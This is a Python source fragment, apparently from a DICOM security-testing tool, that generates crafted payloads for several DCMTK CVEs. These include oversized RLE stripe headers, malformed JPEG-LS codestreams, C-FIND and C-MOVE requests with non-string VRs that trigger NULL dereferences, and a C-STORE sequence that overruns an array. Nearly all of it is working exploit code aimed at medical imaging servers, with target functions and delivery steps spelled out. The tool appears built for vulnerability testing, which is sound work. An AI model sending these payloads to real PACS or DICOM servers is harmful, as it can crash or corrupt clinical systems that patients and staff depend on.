                Element.raw(tag=0x7FE00010, vr='OW', value=b'\x80' * 32),
            ]
            results.append(AttackResult(
                name=f'cve_2025_25474_{idx:02d}_diinpxt_{label}',
                category='cve',
                payload=CVEAttacks._image_part10(
                    CVEAttacks._ds_bytes(elems), EXPLICIT_LE),
                description=f'BitsAllocated={bits_alloc}, BitsStored={bits_stored}, '
                            f'HighBit={high_bit} on 256×256 image with 32-byte '
                            'PixelData',
                expected_behavior='DiInputPixelTemplate::convert must validate '
                                  'BitsStored <= BitsAllocated and bound-check '
                                  'input pixel length',
                metadata={'cve': 'CVE-2025-25474', 'product': 'DCMTK',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': EXPLICIT_LE,
                          'bug_class': 'buffer-overflow',
                          'target_func': 'DiInputPixelTemplate::convert (diinpxt.h)',
                          'target_field': '(0028,0100..0102) BitsAllocated/BitsStored/HighBit'}
            ))

        return results

    @staticmethod
    def cve_2025_25475_dcmtk_rle_bad_header() -> List[AttackResult]:
        """
        CVE-2025-25475: NULL pointer dereference / out-of-bounds fragment walk
        in DCMTK ``DcmRLECodecDecoder::decode`` (``dcmdata/libsrc/dcrleccd.cc``).

        In DCMTK 3.6.6, ``DcmRLECodecDecoder`` reads the 64-byte RLE header
        (``numberOfStripes`` + 15 stripe offsets) from the first pixel fragment
        and advances across fragments via ``pixSeq->getItem(pixItem, currentItem++)``
        when a stripe offset exceeds ``fragmentLength``. Malformed stripe counts
        and offsets that point past the available fragments trigger NULL/invalid
        fragment dereferences in the RLE codec.
        """
        RLE_LOSSLESS = '1.2.840.10008.1.2.5'
        results = []

        # Variant 1: RLE header declares 0xFFFFFFFF stripes.
        hdr_over = struct.pack('<I', 0xFFFFFFFF) + b'\x00' * 60
        epd1 = EncapsulatedPixelData(transfer_syntax=RLE_LOSSLESS)
        epd1.clear_offset_table()
        epd1.add_fragment(hdr_over)
        elems1 = [
            Element(0x0008, 0x0060, 'CS', 'OT'),
            Element(0x0028, 0x0002, 'US', 1),
            Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
            Element(0x0028, 0x0010, 'US', 16),
            Element(0x0028, 0x0011, 'US', 16),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr='OB', value=epd1.encode(),
                        length=0xFFFFFFFF),
        ]
        results.append(AttackResult(
            name='cve_2025_25475_01_rle_header_overdeclared_stripes',
            category='cve',
            payload=CVEAttacks._image_part10(
                CVEAttacks._ds_bytes(elems1), RLE_LOSSLESS),
            description='Encapsulated RLE Lossless header declares 0xFFFFFFFF '
                        'stripes in a 64-byte fragment',
            expected_behavior='DcmRLECodecDecoder must reject invalid stripe '
                              'counts and null-check fragments',
            metadata={'cve': 'CVE-2025-25475', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': RLE_LOSSLESS,
                      'bug_class': 'null-deref',
                      'target_func': 'DcmRLECodecDecoder::decode (dcrleccd.cc)',
                      'target_field': '(7FE0,0010) RLE header numberOfStripes'}
        ))

        # Variant 2: numberOfStripes == 3 (matches SamplesPerPixel=3 *
        # BytesAllocated=1 at dcrleccd.cc:200), but stripe offsets point past the
        # single 68-byte fragment so the fragment-walk loop at dcrleccd.cc:242
        # advances past the end of pixSeq.
        hdr_offsets = struct.pack('<IIII', 3, 64, 4096, 8192) + b'\x00' * 48 + b'\x00\x41\x00\x42'
        epd2 = EncapsulatedPixelData(transfer_syntax=RLE_LOSSLESS)
        epd2.clear_offset_table()
        epd2.add_fragment(hdr_offsets)
        elems2 = [
            Element(0x0008, 0x0060, 'CS', 'OT'),
            Element(0x0028, 0x0002, 'US', 3),
            Element(0x0028, 0x0004, 'CS', 'RGB'),
            Element(0x0028, 0x0006, 'US', 0),
            Element(0x0028, 0x0010, 'US', 16),
            Element(0x0028, 0x0011, 'US', 16),
            Element(0x0028, 0x0100, 'US', 8),
            Element(0x0028, 0x0101, 'US', 8),
            Element(0x0028, 0x0102, 'US', 7),
            Element(0x0028, 0x0103, 'US', 0),
            Element.raw(tag=0x7FE00010, vr='OB', value=epd2.encode(),
                        length=0xFFFFFFFF),
        ]
        results.append(AttackResult(
            name='cve_2025_25475_02_rle_stripe_offset_past_fragment',
            category='cve',
            payload=CVEAttacks._image_part10(
                CVEAttacks._ds_bytes(elems2), RLE_LOSSLESS),
            description='RLE Lossless with valid numberOfStripes=3 (RGB 8-bit) '
                        'whose stripe offsets (4096, 8192) exceed the single '
                        '68-byte fragment',
            expected_behavior='DcmRLECodecDecoder must bound-check stripe '
                              'offsets against available fragments',
            metadata={'cve': 'CVE-2025-25475', 'product': 'DCMTK',
                      'delivery_hint': 'cstore',
                      'transfer_syntax': RLE_LOSSLESS,
                      'bug_class': 'null-deref',
                      'target_func': 'DcmRLECodecDecoder::decode (dcrleccd.cc)',
                      'target_field': '(7FE0,0010) RLE stripe offset table'}
        ))

        return results

    @staticmethod
    def cve_2025_2357_dcmtk_jpegls_corrupt_stream() -> List[AttackResult]:
        """
        CVE-2025-2357: memory corruption in DCMTK ``dcmjpls`` (bundled CharLS
        JPEG-LS decoder in DCMTK 3.6.6) when decoding a malformed JPEG-LS
        codestream.
        """
        JPEGLS_LOSSLESS = '1.2.840.10008.1.2.4.80'
        results = []

        # Variant 1: SOI + JPEG-LS SOF55 (0xFFF7) with truncated parameters.
        stream1 = bytes.fromhex('FFD8FFF7000B08') + b'\x00' * 6
        # Variant 2: SOI + SOF55 declaring 65535x65535 16-bit 3-component frame
        # against a 16x16 8-bit 1-component DICOM header + LSE (0xFFF8) + SOS.
        stream2 = (
            b'\xFF\xD8'
            + b'\xFF\xF7\x00\x11\x10\xFF\xFF\xFF\xFF\x03\x01\x11\x00\x02\x11\x00\x03\x11\x00'
            + b'\xFF\xF8\x00\x0D\x01\xFF\xFF\x00\x01\x00\x02\x00\x03\x00\x40'
            + b'\xFF\xDA\x00\x08\x01\x01\x00\x00\x00\x00\xFF\xD9'
        )

        for idx, (stream, label, desc) in enumerate((
            (stream1, 'truncated_sof55',
             'JPEG-LS codestream truncated mid-SOF55 marker (0xFFF7)'),
            (stream2, 'oversized_sof55_lse',
             'JPEG-LS SOF55 declares 65535×65535×3 16-bit frame vs 16×16×1 '
             '8-bit DICOM header'),
        ), 1):
            epd = EncapsulatedPixelData(transfer_syntax=JPEGLS_LOSSLESS)
            epd.clear_offset_table()
            epd.add_fragment(stream)
            elems = [
                Element(0x0008, 0x0060, 'CS', 'OT'),
                Element(0x0028, 0x0002, 'US', 1),
                Element(0x0028, 0x0004, 'CS', 'MONOCHROME2'),
                Element(0x0028, 0x0010, 'US', 16),
                Element(0x0028, 0x0011, 'US', 16),
                Element(0x0028, 0x0100, 'US', 8),
                Element(0x0028, 0x0101, 'US', 8),
                Element(0x0028, 0x0102, 'US', 7),
                Element(0x0028, 0x0103, 'US', 0),
                Element.raw(tag=0x7FE00010, vr='OB', value=epd.encode(),
                            length=0xFFFFFFFF),
            ]
            results.append(AttackResult(
                name=f'cve_2025_2357_{idx:02d}_jpegls_{label}',
                category='cve',
                payload=CVEAttacks._image_part10(
                    CVEAttacks._ds_bytes(elems), JPEGLS_LOSSLESS),
                description=desc,
                expected_behavior='dcmjpls must validate SOF55/LSE marker lengths '
                                  'and reconcile dimensions with the DICOM header',
                metadata={'cve': 'CVE-2025-2357', 'product': 'DCMTK',
                          'delivery_hint': 'cstore',
                          'transfer_syntax': JPEGLS_LOSSLESS,
                          'bug_class': 'memory-corruption',
                          'target_func': 'DJLSDecompress / CharLS (dcmjpls)',
                          'target_field': '(7FE0,0010) JPEG-LS codestream'}
            ))

        return results

    @staticmethod
    def cve_2025_14841_dcmtk_qr_find_move_null_string() -> List[AttackResult]:
        """
        CVE-2025-14841: NULL pointer dereference / memory corruption in DCMTK
        ``DcmQueryRetrieveIndexDatabaseHandle::startFindRequest``
        (``dcmqrdb/libsrc/dcmqrdbi.cc:1365``) and ``startMoveRequest``
        (``dcmqrdbi.cc:2047``).

        In DCMTK 3.6.6, both functions iterate over the request identifier
        elements and execute::

            char *s = NULL;
            dcelem->getString(s);
            OFStandard::strlcpy(elem.PValueField, s, elem.ValueLength+1);

        When Explicit VR Little Endian is negotiated and ``(0008,0052)``
        ``QueryRetrieveLevel`` or any ``DB_TagSupported`` identifier tag (such
        as ``(0020,000D)`` ``StudyInstanceUID``) is sent with a non-string VR
        (e.g. ``US``) and non-zero length, ``getString(s)`` fails and leaves
        ``s == NULL``, causing ``strlcpy`` to dereference ``NULL``.
        """
        STUDY_ROOT_FIND = '1.2.840.10008.5.1.4.1.2.2.1'
        STUDY_ROOT_MOVE = '1.2.840.10008.5.1.4.1.2.2.2'
        EXPLICIT_LE = EXPLICIT_VR_LITTLE_ENDIAN_UID
        results = []

        # Variant 1: Study Root C-FIND-RQ with (0008,0052) and (0020,000D)
        # encoded as VR US under Explicit VR LE -> startFindRequest NULL deref.
        find_ident = CVEAttacks._ds_bytes([
            Element.raw(tag=0x00080052, vr=b'US', value=b'ST'),
            Element(0x0010, 0x0010, 'PN', '*'),
            Element.raw(tag=0x0020000D, vr=b'US', value=b'1234'),
        ])
        find_steps = [
            CVEAttacks._associate_rq(STUDY_ROOT_FIND, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1,
                                     transfer_syntax_uid=EXPLICIT_LE),
            CVEAttacks._pdata(1, CVEAttacks._c_find_rq_command(STUDY_ROOT_FIND, 1),
                              find_ident),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2025_14841_01_cfind_nonstring_qr_level',
            category='cve',
            payload=b''.join(find_steps),
            description='Study Root C-FIND-RQ in Explicit VR LE encoding '
                        'QueryRetrieveLevel (0008,0052) and StudyInstanceUID '
                        '(0020,000D) with VR US so startFindRequest calls '
                        'strlcpy(PValueField, NULL, ...)',
            expected_behavior='startFindRequest must check dcelem->getString(s) '
                              'and s != NULL before calling strlcpy',
            metadata={'cve': 'CVE-2025-14841', 'product': 'DCMTK',
                      'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-FIND',
                      'steps': find_steps,
                      'bug_class': 'null-deref',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::startFindRequest',
                      'target_field': '(0008,0052)/(0020,000D) VR US in C-FIND identifier'}
        ))

        # Variant 2: Study Root C-MOVE-RQ with valid (0008,0052) CS='STUDY' and
        # (0020,000D) StudyInstanceUID encoded as VR US -> startMoveRequest
        # NULL deref at dcmqrdbi.cc:2049.
        move_ident = CVEAttacks._ds_bytes([
            Element(0x0008, 0x0052, 'CS', 'STUDY'),
            Element.raw(tag=0x0020000D, vr=b'US', value=b'1234'),
        ])
        move_steps = [
            CVEAttacks._associate_rq(STUDY_ROOT_MOVE, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1,
                                     transfer_syntax_uid=EXPLICIT_LE),
            CVEAttacks._pdata(1, CVEAttacks._c_move_rq_command(STUDY_ROOT_MOVE, 'C_SCARE', 2),
                              move_ident),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2025_14841_02_cmove_nonstring_qr_identifier',
            category='cve',
            payload=b''.join(move_steps),
            description='Study Root C-MOVE-RQ in Explicit VR LE encoding '
                        'StudyInstanceUID (0020,000D) with VR US so '
                        'startMoveRequest calls strlcpy(PValueField, NULL, ...)',
            expected_behavior='startMoveRequest must check dcelem->getString(s) '
                              'and s != NULL before calling strlcpy',
            metadata={'cve': 'CVE-2025-14841', 'product': 'DCMTK',
                      'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-MOVE',
                      'steps': move_steps,
                      'bug_class': 'null-deref',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::startMoveRequest',
                      'target_field': '(0020,000D) StudyInstanceUID VR US in C-MOVE identifier'}
        ))

        return results

    @staticmethod
    def cve_2021_41687_41688_41690_dcmtk_qr_free_dos() -> List[AttackResult]:
        """
        CVE-2021-41687, CVE-2021-41688, and CVE-2021-41690: improper pointer/list
        cleanup and memory-free flaws in DCMTK ``dcmqrdb`` C-FIND and C-MOVE
        request handling (``dcmqrdb/libsrc/dcmqrdbi.cc`` in DCMTK 3.6.6).

        In DCMTK 3.6.6:
          * ``startFindRequest`` (lines 1399-1405) returns on an illegal
            ``(0008,0052) QueryRetrieveLevel`` without freeing already-appended
            nodes in ``handle_->findRequestList``;
          * ``startMoveRequest`` (lines 2069-2075) returns on an illegal
            ``QueryRetrieveLevel`` without freeing either ``elem.PValueField``
            or ``handle_->findRequestList``;
          * Hierarchical key validation failure in ``testFindRequestList`` /
            ``testMoveRequestList`` across back-to-back queries exercises
            ``DB_FreeElementList`` cleanup paths on the same association.
        """
        STUDY_ROOT_FIND = '1.2.840.10008.5.1.4.1.2.2.1'
        STUDY_ROOT_MOVE = '1.2.840.10008.5.1.4.1.2.2.2'
        results = []

        # CVE-2021-41687: C-FIND identifier with supported tags followed by an
        # illegal QueryRetrieveLevel and a second C-FIND on the same association.
        ident_41687 = (
            Element(0x0008, 0x0050, 'SH', 'ACC001').encode(implicit_vr=True)
            + Element(0x0010, 0x0010, 'PN', 'Doe^John').encode(implicit_vr=True)
            + Element(0x0010, 0x0020, 'LO', 'PAT001').encode(implicit_vr=True)
            + Element(0x0008, 0x0052, 'CS', 'INVALID_QR_LEVEL').encode(implicit_vr=True)
            + Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.41687').encode(implicit_vr=True)
        )
        steps_41687 = [
            CVEAttacks._associate_rq(STUDY_ROOT_FIND, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, CVEAttacks._c_find_rq_command(STUDY_ROOT_FIND, 1),
                              ident_41687),
            CVEAttacks._pdata(1, CVEAttacks._c_find_rq_command(STUDY_ROOT_FIND, 2),
                              ident_41687),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2021_41687_01_cfind_illegal_qr_level_after_keys',
            category='cve',
            payload=b''.join(steps_41687),
            description='Back-to-back Study Root C-FIND-RQs placing supported '
                        'keys ahead of an illegal QueryRetrieveLevel (0008,0052)',
            expected_behavior='startFindRequest must free findRequestList and '
                              'PValueField on every error path',
            metadata={'cve': 'CVE-2021-41687',
                      'related_cve': 'CVE-2021-41688, CVE-2021-41690',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-FIND',
                      'steps': steps_41687,
                      'bug_class': 'improper-free-or-leak',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::startFindRequest'}
        ))

        # CVE-2021-41688: C-MOVE identifier with supported keys followed by an
        # illegal QueryRetrieveLevel where startMoveRequest returns without
        # freeing elem.PValueField or handle_->findRequestList.
        ident_41688 = (
            Element(0x0010, 0x0020, 'LO', 'PAT002').encode(implicit_vr=True)
            + Element(0x0020, 0x000D, 'UI', '1.2.3.4.5.41688').encode(implicit_vr=True)
            + Element(0x0008, 0x0052, 'CS', 'BAD_MOVE_LEVEL').encode(implicit_vr=True)
        )
        steps_41688 = [
            CVEAttacks._associate_rq(STUDY_ROOT_MOVE, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, CVEAttacks._c_move_rq_command(STUDY_ROOT_MOVE, 'C_SCARE', 1),
                              ident_41688),
            CVEAttacks._pdata(1, CVEAttacks._c_move_rq_command(STUDY_ROOT_MOVE, 'C_SCARE', 2),
                              ident_41688),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2021_41688_01_cmove_illegal_qr_level_cleanup',
            category='cve',
            payload=b''.join(steps_41688),
            description='Back-to-back Study Root C-MOVE-RQs with supported keys '
                        'followed by an illegal QueryRetrieveLevel (0008,0052)',
            expected_behavior='startMoveRequest must free elem.PValueField and '
                              'findRequestList before returning on invalid level',
            metadata={'cve': 'CVE-2021-41688',
                      'related_cve': 'CVE-2021-41687, CVE-2021-41690',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-MOVE',
                      'steps': steps_41688,
                      'bug_class': 'improper-free-or-leak',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::startMoveRequest'}
        ))

        # CVE-2021-41690: Study Root C-FIND with conflicting hierarchy levels
        # (STUDY level with IMAGE-only SOPInstanceUID and duplicate keys) that
        # forces testFindRequestList rejection and DB_FreeElementList cleanup.
        ident_41690 = (
            Element(0x0008, 0x0018, 'UI', '1.2.3.4.5.41690.1').encode(implicit_vr=True)
            + Element(0x0008, 0x0052, 'CS', 'STUDY').encode(implicit_vr=True)
            + Element(0x0020, 0x000E, 'UI', '1.2.3.4.5.41690.2').encode(implicit_vr=True)
        )
        steps_41690 = [
            CVEAttacks._associate_rq(STUDY_ROOT_FIND, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, CVEAttacks._c_find_rq_command(STUDY_ROOT_FIND, 1),
                              ident_41690),
            raw_release_rq(),
        ]
        results.append(AttackResult(
            name='cve_2021_41690_01_cfind_hierarchy_mismatch_cleanup',
            category='cve',
            payload=b''.join(steps_41690),
            description='Study Root C-FIND-RQ with STUDY QueryRetrieveLevel '
                        'combined with SERIES/IMAGE unique keys triggering '
                        'testFindRequestList / DB_FreeElementList',
            expected_behavior='dcmqrdb must safely release request-list elements '
                              'when hierarchical key validation fails',
            metadata={'cve': 'CVE-2021-41690',
                      'related_cve': 'CVE-2021-41687, CVE-2021-41688',
                      'product': 'DCMTK', 'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'Study Root C-FIND',
                      'steps': steps_41690,
                      'bug_class': 'improper-free-or-leak',
                      'target_func': 'testFindRequestList / DB_FreeElementList'}
        ))

        return results

    @staticmethod
    def cve_2026_10194_dcmtk_delete_oldest_images_oob() -> List[AttackResult]:
        """
        CVE-2026-10194: out-of-bounds array access / memory corruption in DCMTK
        ``DcmQueryRetrieveIndexDatabaseHandle::deleteOldestImages``
        (``dcmqrdb/libsrc/dcmqrdbi.cc:2433-2490``).

        In DCMTK 3.6.6, ``deleteOldestImages`` populates ``StudyArray[nbimages++]``
        for images matching ``StudyUID`` and then loops::

            while (DeletedSize < RequiredSize) {
                DB_IdxRead(StudyArray[s].idxCounter, &idxRemoveRec);
                ...
                DeletedSize += StudyArray[s++].ImageSize;
            }

        without checking ``s < nbimages``. When an incoming C-STORE for an
        existing ``StudyInstanceUID`` has ``RequiredSize`` larger than the sum
        of the study's existing ``ImageSize`` entries under quota pressure,
        ``StudyArray[s++]`` walks past ``nbimages`` into uninitialized heap
        memory.
        """
        sop_class = SECONDARY_CAPTURE_SOP_CLASS_UID
        shared_study = '1.2.826.0.1.3680043.10.543.10194.1'

        def _study_instance(inst_suffix: int, pixel_len: int) -> Tuple[str, bytes]:
            inst_uid = f'{shared_study}.{inst_suffix}'
            ds = Dataset()
            ds / Element(0x0008, 0x0016, 'UI', sop_class)
            ds / Element(0x0008, 0x0018, 'UI', inst_uid)
            ds / Element(0x0008, 0x0060, 'CS', 'OT')
            ds / Element(0x0010, 0x0010, 'PN', 'Quota^Eviction')
            ds / Element(0x0010, 0x0020, 'LO', 'CVE202610194')
            ds / Element(0x0020, 0x000D, 'UI', shared_study)
            ds / Element(0x0020, 0x000E, 'UI', f'{shared_study}.2')
            ds / Element(0x0028, 0x0002, 'US', 1)
            ds / Element(0x0028, 0x0004, 'CS', 'MONOCHROME2')
            ds / Element(0x0028, 0x0010, 'US', 16)
            ds / Element(0x0028, 0x0011, 'US', 16)
            ds / Element(0x0028, 0x0100, 'US', 8)
            ds / Element(0x0028, 0x0101, 'US', 8)
            ds / Element(0x0028, 0x0102, 'US', 7)
            ds / Element(0x0028, 0x0103, 'US', 0)
            ds / Element.raw(tag=0x7FE00010, vr=b'OB', value=b'\x55' * pixel_len)
            return inst_uid, ds.encode(implicit_vr=True)

        uid1, ds1 = _study_instance(1, 256)
        uid2, ds2 = _study_instance(2, 256)
        uid3, ds3 = _study_instance(3, 8192)
        steps = [
            CVEAttacks._associate_rq(sop_class, called_ae='DCMQRSCP',
                                     calling_ae='C_SCARE', context_id=1),
            CVEAttacks._pdata(1, CVEAttacks._c_store_rq_command(sop_class, uid1, 1), ds1),
            CVEAttacks._pdata(1, CVEAttacks._c_store_rq_command(sop_class, uid2, 2), ds2),
            CVEAttacks._pdata(1, CVEAttacks._c_store_rq_command(sop_class, uid3, 3), ds3),
            raw_release_rq(),
        ]
        return [AttackResult(
            name='cve_2026_10194_01_quota_eviction_required_size_exceeds_study',
            category='cve',
            payload=b''.join(steps),
            description='Multi-C-STORE sequence storing two small instances '
                        '(256 B) then a larger instance (8192 B) in the same '
                        'StudyInstanceUID so deleteOldestImages RequiredSize '
                        'exceeds total StudySize and overruns StudyArray[nbimages]',
            expected_behavior='deleteOldestImages must bound-check s < nbimages '
                              'and nbimages < MAX_NUMBER_OF_IMAGES',
            metadata={'cve': 'CVE-2026-10194', 'product': 'DCMTK',
                      'target_role': 'scp-server',
                      'target_component': 'dcmqrdb',
                      'protocol': 'C-STORE quota eviction',
                      'steps': steps,
                      'study_instance_uid': shared_study,
                      'bug_class': 'oob-read',
                      'target_func': 'DcmQueryRetrieveIndexDatabaseHandle::deleteOldestImages'}
        )]
